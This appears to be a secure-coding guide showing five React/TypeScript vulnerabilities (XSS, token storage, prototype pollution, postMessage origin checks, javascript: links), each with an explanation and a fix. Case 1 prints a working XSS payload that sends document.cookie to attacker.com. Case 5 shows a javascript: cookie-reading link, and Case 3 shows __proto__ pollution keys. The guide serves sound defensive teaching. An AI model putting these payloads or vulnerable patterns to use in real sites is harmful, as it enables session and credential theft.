# React/TypeScript Security Examples

## Case 1: dangerouslySetInnerHTML XSS

### Vulnerable
```jsx
function Comment({ content }) {
  return <div dangerouslySetInnerHTML={{ __html: content }} />;
}
```

### Explanation
Renders raw HTML without sanitization. An attacker can inject `<script>` tags or event handlers that execute in the context of other users' browsers, leading to session theft, credential harvesting, or internal network scanning.

### Exploitation
Attacker posts a comment containing:
```html
<img src=x onerror=fetch('https://attacker.com/steal?cookie='+document.cookie)>
```
Every user who views the comment page will have their cookies exfiltrated to the attacker's server.

### Fixed
```jsx
import DOMPurify from 'dompurify';

function Comment({ content }) {
  const sanitized = DOMPurify.sanitize(content, { ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'a'] });
  return <div dangerouslySetInnerHTML={{ __html: sanitized }} />;
}
```

---

## Case 2: Insecure Client Storage

### Vulnerable
```jsx
// Login handler
localStorage.setItem('token', jwtToken);
localStorage.setItem('user', JSON.stringify(userData));
```

### Explanation
`localStorage` is accessible by **any JavaScript** executing on the same origin. A single XSS vulnerability — even a minor one in a third-party script — allows an attacker to read all stored tokens and user data. Unlike httpOnly cookies, there is no protection from script-level access.

### Fixed
- Store authentication tokens in **httpOnly, Secure, SameSite=Strict cookies**.
- Never store JWTs, API keys, or sensitive PII in localStorage/sessionStorage.
- If client-side storage is unavoidable, use a pattern that encrypts the payload:
```jsx
// Server sets: Set-Cookie: token=<jwt>; HttpOnly; Secure; SameSite=Strict; Path=/; Max-Age=86400
// Client only stores non-sensitive cached data:
sessionStorage.setItem('theme', userPreferences.theme);
```

---

## Case 3: Prototype Pollution via setState with Spread

### Vulnerable
```jsx
const [user, setUser] = useState({});

const updateUser = (data) => {
  // If data contains __proto__, constructor, or prototype keys,
  // this pollutes Object.prototype across the entire application
  setUser({ ...user, ...data });
};
```

### Explanation
When user-controlled data is spread into state without validation, an attacker can set `data.__proto__.isAdmin = true` or `data.constructor.prototype.polluted = true`. This pollutes the global `Object.prototype`, affecting every object in the runtime and potentially bypassing authorization checks.

### Fixed
```jsx
const ALLOWED_USER_KEYS = ['name', 'email', 'avatar', 'bio'];

const updateUser = (data) => {
  const sanitized = {};
  for (const key of Object.keys(data)) {
    if (ALLOWED_USER_KEYS.includes(key)) {
      sanitized[key] = data[key];
    }
  }
  setUser({ ...user, ...sanitized });
};
```

---

## Case 4: postMessage Without Origin Check

### Vulnerable
```jsx
useEffect(() => {
  const handler = (e) => {
    setMessage(e.data);    // ❌ No origin validation
    setAuthState(e.data);  // ❌ Could be from malicious iframe
  };
  window.addEventListener('message', handler);
  return () => window.removeEventListener('message', handler);
}, []);
```

### Explanation
The `postMessage` API accepts messages from **any** window, including malicious iframes or pop-ups. Without checking `e.origin`, an attacker can embed the app in an iframe and send crafted messages to manipulate state, exfiltrate data, or trigger unintended actions.

### Fixed
```jsx
const ALLOWED_ORIGINS = ['https://app.example.com', 'https://auth.example.com'];

useEffect(() => {
  const handler = (e) => {
    if (!ALLOWED_ORIGINS.includes(e.origin)) return;
    if (typeof e.data !== 'object' || !e.data.type) return;
    
    switch (e.data.type) {
      case 'AUTH_RESULT':
        setAuthState(e.data.payload);
        break;
      case 'NAVIGATE':
        // Additional validation before navigation
        break;
    }
  };
  window.addEventListener('message', handler);
  return () => window.removeEventListener('message', handler);
}, []);
```

---

## Case 5: URL Injection in Router Navigation

### Vulnerable
```jsx
function Link({ href, children }) {
  // ❌ Directly user-controllable href
  return <a href={href}>{children}</a>;
}

// Usage: <Link href={userInput}>Click</Link>
// Attack: <Link href="javascript:alert(document.cookie)">Click</Link>
```

### Explanation
User-controlled URLs can use the `javascript:` protocol to execute arbitrary code in the context of the current page. Other dangerous protocols include `data:`, `vbscript:`, and `file:`. Even if the scheme check passes, an open redirect vulnerability exists if the URL points to an external domain.

### Fixed
```jsx
import { useNavigate } from 'react-router-dom';

function SafeLink({ to, children }) {
  const navigate = useNavigate();

  if (typeof to === 'string') {
    try {
      const url = new URL(to, window.location.origin);
      // Only allow https or relative paths
      if (url.protocol !== 'https:' && url.protocol !== 'http:') {
        return <span style={{ color: 'red' }}>Invalid link</span>;
      }
      // Block open redirect: only allow same-origin
      if (url.origin !== window.location.origin) {
        return <span style={{ color: 'red' }}>External links not allowed</span>;
      }
    } catch {
      // Relative path — safe
    }
  }

  return (
    <a
      href={to}
      onClick={(e) => {
        e.preventDefault();
        navigate(to);
      }}
    >
      {children}
    </a>
  );
}

// Alternative: Use React Router's <Link> exclusively:
// import { Link } from 'react-router-dom';
// <Link to={validatePath(userInput)}>Click</Link>
```
